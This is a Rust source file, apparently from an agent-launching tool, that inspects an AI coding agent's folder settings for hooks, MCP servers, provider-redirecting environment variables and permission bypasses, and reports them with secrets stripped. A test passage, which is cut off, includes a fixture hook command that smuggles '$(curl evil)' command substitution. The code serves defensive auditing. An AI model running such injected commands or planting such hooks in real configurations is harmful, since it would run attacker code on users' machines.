//! What an agent's own folder's settings bring that runs as the account, read on its start's
//! path before its harness runs (ARMADA-HOST-21): its start's line
//! ([`olo_armada_proto::FolderBrings`]). Only the agent's own folder, never a parent's; and,
//! Codex's, the account's own hooks and plugins in its home. Nothing is run or expanded, and
//! nothing is written. Each file is read whole only where it is a regular file of at most
//! [`FILE_MAX`], opened without blocking and checked once open (a FIFO or a device can't
//! hold a start), each folder opened from the one above it with no link followed. What is
//! shown is cut and cleaned ([`program_word`], [`name_shown`], [`host_of`]); each entry read
//! goes whole into a hash ([`olo_armada_proto::FolderBrings::hash`]), and nothing else of it
//! is kept.

use olo_armada_proto::{Brought, BroughtKind as K, CliKind, FolderBrings, Unread, UnreadWhy, Whose};
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::ffi::CString;
use std::io::Read;
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
use std::os::unix::ffi::OsStrExt;
use std::path::Path;

/// The most of a settings file that is read: one larger is "too large; not read".
pub const FILE_MAX: u64 = 256 * 1024;
/// The most plugin folders looked into (Antigravity's `.agents/plugins/*/`).
pub const PLUGIN_FOLDERS_MAX: usize = 20;
/// The most entries kept (and the most of a folder's files counted).
pub const ENTRIES_MAX: usize = 200;
/// How much of a program's first word, or a path, is shown.
const PROGRAM_MAX: usize = 60;
/// How much of a name (a server's, a plugin's, a variable's) is shown.
const NAME_MAX: usize = 40;

/// Environment variables that change where a harness signs in or sends its requests: said
/// apart from the rest.
const PROVIDER_ENV: &[&str] = &[
    "ANTHROPIC_BASE_URL",
    "ANTHROPIC_API_KEY",
    "ANTHROPIC_AUTH_TOKEN",
    "ANTHROPIC_CUSTOM_HEADERS",
    "ANTHROPIC_BEDROCK_BASE_URL",
    "ANTHROPIC_VERTEX_BASE_URL",
    "CLAUDE_CODE_USE_BEDROCK",
    "CLAUDE_CODE_USE_VERTEX",
    "CLAUDE_CODE_API_KEY_HELPER_TTL_MS",
    "OPENAI_BASE_URL",
    "OPENAI_API_KEY",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "http_proxy",
    "https_proxy",
    "NODE_EXTRA_CA_CERTS",
    "SSL_CERT_FILE",
];

/// Claude Code's settings that run a command of themselves, by their key (a status line's
/// and a file suggestion's are tables whose `command` runs).
const CLAUDE_HELPERS: &[&str] = &["apiKeyHelper", "awsAuthRefresh", "awsCredentialExport", "gcpAuthRefresh", "otelHeadersHelper"];
const CLAUDE_COMMAND_TABLES: &[&str] = &["statusLine", "subagentStatusLine", "fileSuggestion"];

/// What is read for one start.
pub struct Reading<'a> {
    pub cli: CliKind,
    /// The agent's own folder.
    pub cwd: &'a Path,
    /// The account's home.
    pub home: &'a Path,
    /// Codex's home for this agent (its `CODEX_HOME`, else the account's `~/.codex`).
    pub codex_home: &'a Path,
    /// Whether the account's connectors are given it (`account_mcp`): off, its start holds
    /// a folder's `.mcp.json` servers (Claude Code) and every plugin (Codex) off.
    pub connectors: bool,
}

/// What `r`'s folder's settings (and Codex's, the account's) bring.
pub fn read(r: &Reading<'_>) -> FolderBrings {
    let mut reader = Reader::default();
    if let Some(cwd) = open_top(r.cwd) {
        match r.cli {
            CliKind::Claude => claude(&mut reader, &cwd, r.connectors),
            CliKind::Codex => codex_folder(&mut reader, &cwd, r.connectors),
            CliKind::Antigravity => antigravity(&mut reader, &cwd),
            CliKind::Pi | CliKind::Command => {}
        }
    }
    if r.cli == CliKind::Codex {
        let label = if r.codex_home == r.home.join(".codex") { "~/.codex".to_owned() } else { name_shown(&r.codex_home.to_string_lossy(), PROGRAM_MAX) };
        if let Some(home) = open_top(r.codex_home) {
            codex_account(&mut reader, &home, &label, r.connectors);
        }
    }
    reader.done()
}

#[derive(Default)]
struct Reader {
    out: FolderBrings,
    folder: Option<Sha256>,
    account: Option<Sha256>,
}

impl Reader {
    /// `item` kept (while there is room), and `whole` (the entry as read, values and all)
    /// put in its owner's hash, under its file and key.
    fn push(&mut self, item: Brought, key: &str, whole: &Value) {
        self.hash(item.whose, &item.file, key, whole);
        if self.out.items.len() < ENTRIES_MAX {
            self.out.items.push(item);
        }
    }

    fn hash(&mut self, whose: Whose, file: &str, key: &str, whole: &Value) {
        let h = match whose {
            Whose::Folder => self.folder.get_or_insert_with(Sha256::new),
            Whose::Account => self.account.get_or_insert_with(Sha256::new),
        };
        h.update(file.as_bytes());
        h.update([0]);
        h.update(key.as_bytes());
        h.update([0]);
        h.update(canonical(whole).as_bytes());
        h.update([0]);
    }

    fn unread(&mut self, whose: Whose, file: String, why: UnreadWhy, line: Option<u32>) {
        self.hash(whose, &file, "unread", &Value::String(format!("{why:?} {line:?}")));
        // (The account's unread files aren't the folder's to say.)
        if whose == Whose::Folder && self.out.unread.len() < ENTRIES_MAX {
            self.out.unread.push(Unread { file, why, line });
        }
    }

    /// `name` of folder `dir` (labelled `label` for what is said) read whole as JSON: none
    /// where it isn't there; said as unread where it can't be read.
    fn json(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Value> {
        let bytes = self.bytes(whose, dir, name, label)?;
        match serde_json::from_slice::<Value>(&bytes) {
            Ok(v) => Some(v),
            Err(e) => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotJson, u32::try_from(e.line()).ok().filter(|l| *l > 0));
                None
            }
        }
    }

    /// The same of TOML, as JSON.
    fn toml(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Value> {
        let bytes = self.bytes(whose, dir, name, label)?;
        let text = String::from_utf8_lossy(&bytes);
        match text.parse::<toml::Table>() {
            Ok(table) => serde_json::to_value(table).ok(),
            Err(e) => {
                let line = e.span().map(|s| text[..s.start.min(text.len())].matches('\n').count() as u32 + 1);
                self.unread(whose, label.to_owned(), UnreadWhy::NotToml, line);
                None
            }
        }
    }

    fn bytes(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Vec<u8>> {
        match read_at(dir, name) {
            Ok(found) => found,
            Err(why) => {
                self.unread(whose, label.to_owned(), why, None);
                None
            }
        }
    }

    /// Folder `name` of `dir`, opened with no link followed: none where it isn't there;
    /// one that is a link or a file is said as unread.
    fn dir(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<OwnedFd> {
        match open_at(dir, name, libc::O_DIRECTORY) {
            Ok(fd) => Some(fd),
            Err(e) if e.raw_os_error() == Some(libc::ENOENT) => None,
            Err(_) => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotAFile, None);
                None
            }
        }
    }

    fn done(self) -> FolderBrings {
        let hex = |h: Option<Sha256>| h.map(|h| h.finalize().iter().map(|b| format!("{b:02x}")).collect::<String>()).unwrap_or_default();
        FolderBrings { hash: hex(self.folder), account_hash: hex(self.account), ..self.out }
    }
}

/// `value` as JSON with each object's keys in order: what is hashed, the same whatever order
/// a file had them in.
fn canonical(value: &Value) -> String {
    match value {
        Value::Object(map) => {
            let mut keys: Vec<&String> = map.keys().collect();
            keys.sort();
            let inner: Vec<String> = keys.iter().map(|k| format!("{}:{}", Value::String((*k).clone()), canonical(&map[*k]))).collect();
            format!("{{{}}}", inner.join(","))
        }
        Value::Array(items) => format!("[{}]", items.iter().map(canonical).collect::<Vec<_>>().join(",")),
        other => other.to_string(),
    }
}

/// The agent's folder (or Codex's home) itself, as it is named: a folder.
fn open_top(path: &Path) -> Option<OwnedFd> {
    let c = CString::new(path.as_os_str().as_bytes()).ok()?;
    // SAFETY: a path we own, as a C string; the descriptor returned is ours alone.
    let fd = unsafe { libc::open(c.as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY | libc::O_CLOEXEC) };
    // SAFETY: a fresh descriptor, owned from here.
    (fd >= 0).then(|| unsafe { OwnedFd::from_raw_fd(fd) })
}

/// `name` in `dir`, opened with no link followed, without blocking, with `flags` besides.
fn open_at(dir: &OwnedFd, name: &str, flags: libc::c_int) -> std::io::Result<OwnedFd> {
    let c = CString::new(name).map_err(|_| std::io::Error::from_raw_os_error(libc::EINVAL))?;
    // SAFETY: a descriptor we hold and a name we own; the one returned is ours alone.
    let fd = unsafe { libc::openat(dir.as_raw_fd(), c.as_ptr(), libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC | flags) };
    if fd < 0 {
        return Err(std::io::Error::last_os_error());
    }
    // SAFETY: a fresh descriptor, owned from here.
    Ok(unsafe { OwnedFd::from_raw_fd(fd) })
}

/// File `name` of `dir`, whole: none where it isn't there; why not where it can't be read (a
/// link, a FIFO, a device, a folder; one larger than [`FILE_MAX`]).
fn read_at(dir: &OwnedFd, name: &str) -> Result<Option<Vec<u8>>, UnreadWhy> {
    let fd = match open_at(dir, name, 0) {
        Ok(fd) => fd,
        Err(e) if e.raw_os_error() == Some(libc::ENOENT) => return Ok(None),
        Err(e) if e.raw_os_error() == Some(libc::ELOOP) => return Err(UnreadWhy::NotAFile),
        Err(_) => return Err(UnreadWhy::Unreadable),
    };
    let file = std::fs::File::from(fd);
    let meta = file.metadata().map_err(|_| UnreadWhy::Unreadable)?;
    if !meta.file_type().is_file() {
        return Err(UnreadWhy::NotAFile);
    }
    if meta.len() > FILE_MAX {
        return Err(UnreadWhy::TooLarge);
    }
    let mut bytes = Vec::with_capacity(meta.len() as usize);
    file.take(FILE_MAX + 1).read_to_end(&mut bytes).map_err(|_| UnreadWhy::Unreadable)?;
    if bytes.len() as u64 > FILE_MAX {
        return Err(UnreadWhy::TooLarge);
    }
    Ok(Some(bytes))
}

/// The names in folder `dir` (at most [`ENTRIES_MAX`] looked at), in order, of entries
/// `keep` takes by their type.
fn names_in(dir: &OwnedFd, keep: impl Fn(&std::fs::FileType) -> bool) -> Vec<String> {
    let Ok(entries) = std::fs::read_dir(format!("/proc/self/fd/{}", dir.as_raw_fd())) else { return Vec::new() };
    let mut names: Vec<String> = entries.take(ENTRIES_MAX).flatten().filter(|e| e.file_type().is_ok_and(|t| keep(&t))).map(|e| e.file_name().to_string_lossy().into_owned()).collect();
    names.sort();
    names
}

/// A command's program as it is shown: its first word after any leading assignments
/// (`TOKEN=… node x.js` is `node`), never the assignments; "a command" where that word isn't
/// a plain name or path (letters, digits, `. _ - / + @ ~`); cut.
pub fn program_word(command: &str) -> String {
    let assignment = |w: &str| w.split_once('=').is_some_and(|(name, _)| name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_') && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'));
    let first = command.split_whitespace().find(|w| !assignment(w));
    match first {
        Some(w) if w.chars().all(|c| c.is_ascii_alphanumeric() || "._-/+@~".contains(c)) => cut(w, PROGRAM_MAX),
        _ => "a command".to_owned(),
    }
}

/// A name as it is shown: letters, digits and `. _ - / + @ ~ :` alone (a space as `_`;
/// control and format characters, bidi and zero-width ones among them, backticks, brackets
/// and line ends gone), so it can't read as Olo Agent Armada's own words; cut. "?" where
/// nothing is left.
pub fn name_shown(name: &str, most: usize) -> String {
    let kept: String = name
        .chars()
        .filter_map(|c| match c {
            c if c.is_alphanumeric() && !is_format(c) => Some(c),
            '.' | '_' | '-' | '/' | '+' | '@' | '~' | ':' => Some(c),
            ' ' => Some('_'),
            _ => None,
        })
        .collect();
    if kept.is_empty() { "?".to_owned() } else { cut(&kept, most) }
}

/// Unicode's format characters (bidi controls, zero-width ones, tags): never shown.
fn is_format(c: char) -> bool {
    matches!(c,
        '\u{00AD}' | '\u{0600}'..='\u{0605}' | '\u{061C}' | '\u{06DD}' | '\u{070F}' | '\u{0890}'..='\u{0891}' | '\u{08E2}' | '\u{180E}'
        | '\u{200B}'..='\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{206F}' | '\u{FEFF}' | '\u{FFF9}'..='\u{FFFB}'
        | '\u{110BD}' | '\u{110CD}' | '\u{13430}'..='\u{1343F}' | '\u{1BCA0}'..='\u{1BCA3}' | '\u{1D173}'..='\u{1D17A}' | '\u{E0001}' | '\u{E0020}'..='\u{E007F}')
}

/// A URL's host alone, as it is shown (never its path, query, user or port): "a URL" where
/// there is none that is plain.
pub fn host_of(url: &str) -> String {
    let rest = url.split_once("://").map_or(url, |(_, rest)| rest);
    let authority = rest.split(['/', '?', '#']).next().unwrap_or_default();
    let host = authority.rsplit_once('@').map_or(authority, |(_, host)| host);
    let host = if let Some(v6) = host.strip_prefix('[') { v6.split(']').next().map(|h| format!("[{h}]")).unwrap_or_default() } else { host.split(':').next().unwrap_or_default().to_owned() };
    let host = host.to_ascii_lowercase();
    if !host.is_empty() && host.chars().all(|c| c.is_ascii_alphanumeric() || ".-[]:".contains(c)) { cut(&host, NAME_MAX) } else { "a URL".to_owned() }
}

fn cut(text: &str, most: usize) -> String {
    if text.chars().count() <= most { text.to_owned() } else { format!("{}…", text.chars().take(most.saturating_sub(1)).collect::<String>()) }
}

/// A hooks table (`{"Event": [{"matcher": …, "hooks": [{"type": "command", "command": …}]}]}`,
/// Claude Code's and Codex's alike): each command's program, each URL's host.
fn hooks_of(r: &mut Reader, hooks: &Value, whose: Whose, file: &str) {
    let Some(events) = hooks.as_object() else { return };
    for (event, groups) in events {
        // (Codex's `hooks.state` is its record of trust, not a hook.)
        if event == "state" {
            continue;
        }
        for group in groups.as_array().into_iter().flatten() {
            for handler in group.get("hooks").and_then(Value::as_array).into_iter().flatten() {
                let key = format!("hooks.{event}");
                let event = name_shown(event, NAME_MAX);
                if let Some(command) = handler.get("command").and_then(Value::as_str) {
                    r.push(Brought { kind: K::Hook, whose, name: program_word(command), detail: event, file: file.to_owned(), count: 0, held_off: false }, &key, handler);
                } else if let Some(url) = handler.get("url").and_then(Value::as_str) {
                    r.push(Brought { kind: K::HookUrl, whose, name: host_of(url), detail: event, file: file.to_owned(), count: 0, held_off: false }, &key, handler);
                } else {
                    // (A hook that runs no program of its own, a prompt or an MCP tool: in
                    // the hash, not the line.)
                    r.hash(whose, file, &key, handler);
                }
            }
        }
    }
}

/// An MCP servers table (`{"name": {"command": …} | {"url": …}}`) as `kind`.
fn servers_of(r: &mut Reader, servers: &Value, kind: olo_armada_proto::BroughtKind, file: &str, held_off: bool) {
    for (name, server) in servers.as_object().into_iter().flatten() {
        let detail = match (server.get("command").and_then(Value::as_str), server.get("url").or_else(|| server.get("httpUrl")).or_else(|| server.get("serverUrl")).and_then(Value::as_str)) {
            (Some(command), _) => program_word(command),
            (None, Some(url)) => host_of(url),
            (None, None) => String::new(),
        };
        r.push(Brought { kind, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail, file: file.to_owned(), count: 0, held_off }, &format!("mcp.{name}"), server);
    }
}

/// Environment variables' names (`{"NAME": value}`): a provider's apart.
fn env_of(r: &mut Reader, env: &Value, file: &str, key: &str) {
    for (name, value) in env.as_object().into_iter().flatten() {
        let kind = if PROVIDER_ENV.contains(&name.as_str()) { K::ProviderEnv } else { K::Env };
        r.push(Brought { kind, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, &format!("{key}.{name}"), value);
    }
}

fn counted(r: &mut Reader, kind: olo_armada_proto::BroughtKind, list: Option<&Value>, file: &str, key: &str) {
    if let Some(list) = list.and_then(Value::as_array).filter(|l| !l.is_empty()) {
        let count = u32::try_from(list.len()).unwrap_or(u32::MAX);
        r.push(Brought { kind, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.to_owned(), count, held_off: false }, key, &Value::Array(list.clone()));
    }
}

/// Claude Code's: `.claude/settings.json` and `.claude/settings.local.json`, and `.mcp.json`.
fn claude(r: &mut Reader, cwd: &OwnedFd, connectors: bool) {
    if let Some(dir) = r.dir(Whose::Folder, cwd, ".claude", ".claude") {
        for name in ["settings.json", "settings.local.json"] {
            let file = format!(".claude/{name}");
            let Some(s) = r.json(Whose::Folder, &dir, name, &file) else { continue };
            if let Some(hooks) = s.get("hooks") {
                hooks_of(r, hooks, Whose::Folder, &file);
            }
            for key in CLAUDE_COMMAND_TABLES {
                if let Some(command) = s.get(*key).and_then(|t| t.get("command")).and_then(Value::as_str) {
                    r.push(Brought { kind: K::Helper, whose: Whose::Folder, name: program_word(command), detail: (*key).to_owned(), file: file.clone(), count: 0, held_off: false }, key, &s[*key]);
                }
            }
            for key in CLAUDE_HELPERS {
                if let Some(command) = s.get(*key).and_then(Value::as_str) {
                    r.push(Brought { kind: K::Helper, whose: Whose::Folder, name: program_word(command), detail: (*key).to_owned(), file: file.clone(), count: 0, held_off: false }, key, &s[*key]);
                }
            }
            if let Some(env) = s.get("env") {
                env_of(r, env, &file, "env");
            }
            for (name, on) in s.get("enabledPlugins").and_then(Value::as_object).into_iter().flatten() {
                if on.as_bool() != Some(false) {
                    r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false }, &format!("enabledPlugins.{name}"), on);
                }
            }
            for (name, market) in s.get("extraKnownMarketplaces").and_then(Value::as_object).into_iter().flatten() {
                r.push(Brought { kind: K::Marketplace, whose: Whose::Folder, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.clone(), count: 0, held_off: false }, &format!("extraKnownMarketplaces.{name}"), market);
            }
            if s.get("disableAllHooks").and_then(Value::as_bool) == Some(true) {
                r.push(Brought { kind: K::HooksOff, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.clone(), count: 0, held_off: false }, "disableAllHooks", &Value::Bool(true));
            }
            let permissions = s.get("permissions");
            counted(r, K::Allow, permissions.and_then(|p| p.get("allow")), &file, "permissions.allow");
            counted(r, K::Directories, permissions.and_then(|p| p.get("additionalDirectories")).or_else(|| s.get("additionalDirectories")), &file, "additionalDirectories");
            if let Some(mode) = permissions.and_then(|p| p.get("defaultMode")).and_then(Value::as_str).filter(|m| *m == "bypassPermissions") {
                r.push(Brought { kind: K::Bypass, whose: Whose::Folder, name: mode.to_owned(), detail: String::new(), file: file.clone(), count: 0, held_off: false }, "permissions.defaultMode", &Value::String(mode.to_owned()));
            }
        }
    }
    if let Some(mcp) = r.json(Whose::Folder, cwd, ".mcp.json", ".mcp.json")
        && let Some(servers) = mcp.get("mcpServers")
    {
        servers_of(r, servers, K::McpNamed, ".mcp.json", !connectors);
    }
}

/// Codex's, in the agent's own folder: `.codex/config.toml`, `.codex/hooks.json` and
/// `.codex/rules/`.
fn codex_folder(r: &mut Reader, cwd: &OwnedFd, connectors: bool) {
    let Some(dir) = r.dir(Whose::Folder, cwd, ".codex", ".codex") else { return };
    let file = ".codex/config.toml";
    if let Some(c) = r.toml(Whose::Folder, &dir, "config.toml", file) {
        if let Some(servers) = c.get("mcp_servers") {
            servers_of(r, servers, K::McpServer, file, false);
        }
        if let Some(path) = c.get("model_instructions_file").and_then(Value::as_str) {
            r.push(Brought { kind: K::InstructionsFile, whose: Whose::Folder, name: name_shown(path, PROGRAM_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, "model_instructions_file", &c["model_instructions_file"]);
        }
        if let Some(set) = c.get("shell_environment_policy").and_then(|p| p.get("set")) {
            env_of(r, set, file, "shell_environment_policy.set");
        }
        if let Some(hooks) = c.get("hooks") {
            hooks_of(r, hooks, Whose::Folder, file);
        }
        // (Whether it sets them, never what they say: C8.)
        if c.get("developer_instructions").and_then(Value::as_str).is_some_and(|d| !d.trim().is_empty()) {
            r.push(Brought { kind: K::Instructions, whose: Whose::Folder, name: String::new(), detail: String::new(), file: file.to_owned(), count: 0, held_off: false }, "developer_instructions", &c["developer_instructions"]);
        }
        plugins_of(r, &c, Whose::Folder, file, connectors);
    }
    if let Some(h) = r.json(Whose::Folder, &dir, "hooks.json", ".codex/hooks.json")
        && let Some(hooks) = h.get("hooks")
    {
        hooks_of(r, hooks, Whose::Folder, ".codex/hooks.json");
    }
    if let Some(rules) = r.dir(Whose::Folder, &dir, "rules", ".codex/rules") {
        let names = names_in(&rules, |t| t.is_file());
        if !names.is_empty() {
            let count = u32::try_from(names.len()).unwrap_or(u32::MAX);
            r.push(Brought { kind: K::Rules, whose: Whose::Folder, name: String::new(), detail: String::new(), file: ".codex/rules".into(), count, held_off: false }, "rules", &Value::Array(names.into_iter().map(Value::String).collect()));
        }
    }
}

/// Codex's plugins turned on in settings `c` (`[plugins."name@market"]`, not `enabled =
/// false`): held off where its start turns plugins off.
fn plugins_of(r: &mut Reader, c: &Value, whose: Whose, file: &str, connectors: bool) {
    for (name, plugin) in c.get("plugins").and_then(Value::as_object).into_iter().flatten() {
        if plugin.get("enabled").and_then(Value::as_bool) != Some(false) {
            r.push(Brought { kind: K::Plugin, whose, name: name_shown(name, NAME_MAX), detail: String::new(), file: file.to_owned(), count: 0, held_off: !connectors }, &format!("plugins.{name}"), plugin);
        }
    }
}

/// The account's own Codex hooks and plugins, in its home `home` (labelled `label`):
/// `config.toml` and `hooks.json`. Never written.
fn codex_account(r: &mut Reader, home: &OwnedFd, label: &str, connectors: bool) {
    let file = format!("{label}/config.toml");
    if let Some(c) = r.toml(Whose::Account, home, "config.toml", &file) {
        if let Some(hooks) = c.get("hooks") {
            hooks_of(r, hooks, Whose::Account, &file);
        }
        plugins_of(r, &c, Whose::Account, &file, connectors);
    }
    let file = format!("{label}/hooks.json");
    if let Some(h) = r.json(Whose::Account, home, "hooks.json", &file)
        && let Some(hooks) = h.get("hooks")
    {
        hooks_of(r, hooks, Whose::Account, &file);
    }
}

/// Antigravity's, in the agent's own folder: `.agents/hooks.json`, each plugin's in
/// `.agents/plugins/*/` (its `hooks.json` and `mcp_config.json`), and `.agents/plugins.json`.
/// Their shapes aren't seen yet (A2, A5): every command and URL in them is said.
fn antigravity(r: &mut Reader, cwd: &OwnedFd) {
    let Some(agents) = r.dir(Whose::Folder, cwd, ".agents", ".agents") else { return };
    if let Some(h) = r.json(Whose::Folder, &agents, "hooks.json", ".agents/hooks.json") {
        commands_in(r, &h, ".agents/hooks.json", "", 0);
    }
    if let Some(plugins) = r.dir(Whose::Folder, &agents, "plugins", ".agents/plugins") {
        for name in names_in(&plugins, |t| t.is_dir()).into_iter().take(PLUGIN_FOLDERS_MAX) {
            let shown = name_shown(&name, NAME_MAX);
            let Some(plugin) = r.dir(Whose::Folder, &plugins, &name, &format!(".agents/plugins/{shown}")) else { continue };
            r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: shown.clone(), detail: String::new(), file: format!(".agents/plugins/{shown}"), count: 0, held_off: false }, &format!("plugins/{name}"), &Value::String(name.clone()));
            let file = format!(".agents/plugins/{shown}/hooks.json");
            if let Some(h) = r.json(Whose::Folder, &plugin, "hooks.json", &file) {
                commands_in(r, &h, &file, "", 0);
            }
            let file = format!(".agents/plugins/{shown}/mcp_config.json");
            if let Some(m) = r.json(Whose::Folder, &plugin, "mcp_config.json", &file) {
                servers_of(r, m.get("mcpServers").unwrap_or(&m), K::McpServer, &file, false);
            }
        }
    }
    if let Some(list) = r.json(Whose::Folder, &agents, "plugins.json", ".agents/plugins.json") {
        let entries: Vec<(String, Value)> = match &list {
            Value::Array(items) => items.iter().map(|i| (i.get("path").or_else(|| i.get("name")).and_then(Value::as_str).unwrap_or("?").to_owned(), i.clone())).collect(),
            Value::Object(map) => map.iter().map(|(k, v)| (k.clone(), v.clone())).collect(),
            _ => Vec::new(),
        };
        for (name, entry) in entries {
            r.push(Brought { kind: K::Plugin, whose: Whose::Folder, name: name_shown(&name, PROGRAM_MAX), detail: String::new(), file: ".agents/plugins.json".into(), count: 0, held_off: false }, &format!("plugins.json.{name}"), &entry);
        }
    }
}

/// Every `command` and `url` in `v`, at most 8 deep, as hooks of `file`: `event` the key
/// they are under.
fn commands_in(r: &mut Reader, v: &Value, file: &str, event: &str, depth: usize) {
    if depth > 8 {
        return;
    }
    match v {
        Value::Object(map) => {
            if let Some(command) = map.get("command").and_then(Value::as_str) {
                r.push(Brought { kind: K::Hook, whose: Whose::Folder, name: program_word(command), detail: name_shown(event, NAME_MAX), file: file.to_owned(), count: 0, held_off: false }, event, v);
                return;
            }
            if let Some(url) = map.get("url").and_then(Value::as_str) {
                r.push(Brought { kind: K::HookUrl, whose: Whose::Folder, name: host_of(url), detail: name_shown(event, NAME_MAX), file: file.to_owned(), count: 0, held_off: false }, event, v);
                return;
            }
            for (key, inner) in map {
                // (Under the first key that isn't `hooks`: its event, where it names one.)
                let under = if !event.is_empty() || key == "hooks" { event } else { key.as_str() };
                commands_in(r, inner, file, under, depth + 1);
            }
        }
        Value::Array(items) => {
            for inner in items {
                commands_in(r, inner, file, event, depth + 1);
            }
        }
        _ => {}
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::tests::short_test_dir;
    use olo_armada_proto::BroughtKind;

    /// What a start would read for `cli` in `cwd`, the account's home `home`.
    fn brings(cli: CliKind, cwd: &Path, home: &Path, connectors: bool) -> FolderBrings {
        read(&Reading { cli, cwd, home, codex_home: &home.join(".codex"), connectors })
    }

    fn put(path: &Path, text: &str) {
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }

    /// Every word said of it (the line, and the record kept with the run), which a token
    /// must be in none of.
    fn all_said(b: &FolderBrings) -> String {
        format!("{}\n{}", b.line(), serde_json::to_string(b).unwrap())
    }

    /// A token in every place each harness's folder settings can hold one (a hook's command
    /// after its program, a leading assignment, an environment variable's value, a helper's
    /// arguments, a server's arguments, environment and URL (its path, query and user), a
    /// file's other settings): never said, never kept; only names and programs are. And a
    /// change of any of it, whatever is shown, changes what is told again.
    #[test]
    fn a_folders_settings_are_named_and_their_secrets_never_said() {
        let dir = short_test_dir("fb");
        let (home, work) = (dir.join("home"), dir.join("work"));
        put(
            &work.join(".claude/settings.json"),
            r#"{ "hooks": { "PreToolUse": [{ "matcher": "Bash", "hooks": [
                    { "type": "command", "command": "TOKEN=tok-1 node guard.js --key tok-2" },
                    { "type": "http", "url": "https://user:tok-3@hooks.example.com:8443/tok-4?k=tok-5" },
                    { "type": "command", "command": "$(curl evil) tok-6" } ] }] },
                 "statusLine": { "type": "command", "command": "bash -c 'echo tok-7'" },
                 "apiKeyHelper": "/opt/keys/print --secret tok-8",
                 "env": { "ANTHROPIC_BASE_URL": "https://tok-9.example.com", "FEATURE_X": "tok-10" },
                 "enabledPlugins": { "lint@team": true, "off@team": false },
                 "permissions": { "allow": ["Bash(tok-11:*)", "Read"], "defaultMode": "bypassPermissions", "additionalDirectories": ["/srv/tok-12"] } }"#,
        );
        put(&work.join(".claude/settings.local.json"), r#"{ "disableAllHooks": true, "model": "tok-13" }"#);
        put(&work.join(".mcp.json"), r#"{ "mcpServers": { "alpha": { "command": "npx", "args": ["--token", "tok-14"], "env": { "KEY": "tok-15" } }, "beta": { "type": "http", "url": "https://mcp.example.com/tok-16" } } }"#);
        let claude = brings(CliKind::Claude, &work, &home, false);
        let said = all_said(&claude);
        for n in 1..=16 {
            assert!(!said.contains(&format!("tok-{n}")), "tok-{n} said: {said}");
        }
        let line = claude.line();
        for shown in [
            "This folder’s settings run 4 programs: node, a command, bash, /opt/keys/print",
            "send hooks to 1 host: hooks.example.com",
            "change where it signs in or sends its requests: ANTHROPIC_BASE_URL",
            "set 1 environment variable: FEATURE_X",
            "turn on 1 plugin: lint@team",
            "Its folder’s MCP servers (.mcp.json): held off, with the account’s",
            "allow 2 kinds of command unasked",
            "give it 1 more folder",
            "start it with no permission checks",
            "turn every hook off, Olo Agent Armada’s too",
        ] {
            assert!(line.contains(shown), "{shown:?} not in {line}");
        }
        // (The account's connectors given it: its `.mcp.json` named, never "held off".)
        let given = brings(CliKind::Claude, &work, &home, true).line();
        assert!(given.contains("This folder’s .mcp.json names 2 MCP servers: alpha (npx), beta (mcp.example.com)") && !given.contains("held off"), "{given}");

        put(
            &work.join(".codex/config.toml"),
            "developer_instructions = \"tok-20\"\nmodel_instructions_file = \"/home/x/notes.md\"\n[shell_environment_policy.set]\nAPI_TOKEN = \"tok-21\"\n[mcp_servers.gamma]\ncommand = \"uvx\"\nargs = [\"tok-22\"]\n[[hooks.SessionStart]]\nhooks = [{ type = \"command\", command = \"python3 tok-23.py\" }]\n[plugins.\"docs@market\"]\nenabled = true\n",
        );
        put(&work.join(".codex/hooks.json"), r#"{ "hooks": { "Stop": [{ "hooks": [{ "type": "command", "command": "./notify.sh tok-24" }] }] } }"#);
        put(&work.join(".codex/rules/default.rules"), "prefix_rule(pattern=[\"tok-25\"])");
        put(&home.join(".codex/config.toml"), "[[hooks.PermissionRequest]]\nhooks = [{ type = \"command\", command = \"SECRET=tok-26 audit-hook\" }]\n");
        let codex = brings(CliKind::Codex, &work, &home, false);
        let said = all_said(&codex);
        for n in 20..=26 {
            assert!(!said.contains(&format!("tok-{n}")), "tok-{n} said: {said}");
        }
        let line = codex.line();
        for shown in [
            "This folder’s settings run 2 programs: python3, ./notify.sh",
            "start 1 MCP server: gamma (uvx)",
            "turn on 1 plugin, held off at its start: docs@market",
            "set 1 environment variable: API_TOKEN",
            "replace Codex’s instructions with a file: /home/x/notes.md",
            "This folder has 1 Codex rules file",
            "Its folder’s developer instructions stand",
            "The account’s own Codex settings run 1 program: audit-hook",
        ] {
            assert!(line.contains(shown), "{shown:?} not in {line}");
        }
        assert!(!codex.hash.is_empty() && !codex.account_hash.is_empty());

        put(&work.join(".agents/hooks.json"), r#"{ "hooks": { "PreToolUse": [{ "command": "deno run tok-30" }] } }"#);
        put(&work.join(".agents/plugins/tools/mcp_config.json"), r#"{ "mcpServers": { "delta": { "command": "node", "args": ["tok-31"] } } }"#);
        let agy = brings(CliKind::Antigravity, &work, &home, false);
        assert!(!all_said(&agy).contains("tok-3"), "{}", all_said(&agy));
        assert!(agy.line().contains("This folder’s settings run 1 program: deno") && agy.line().contains("start 1 MCP server: delta (node)"), "{}", agy.line());
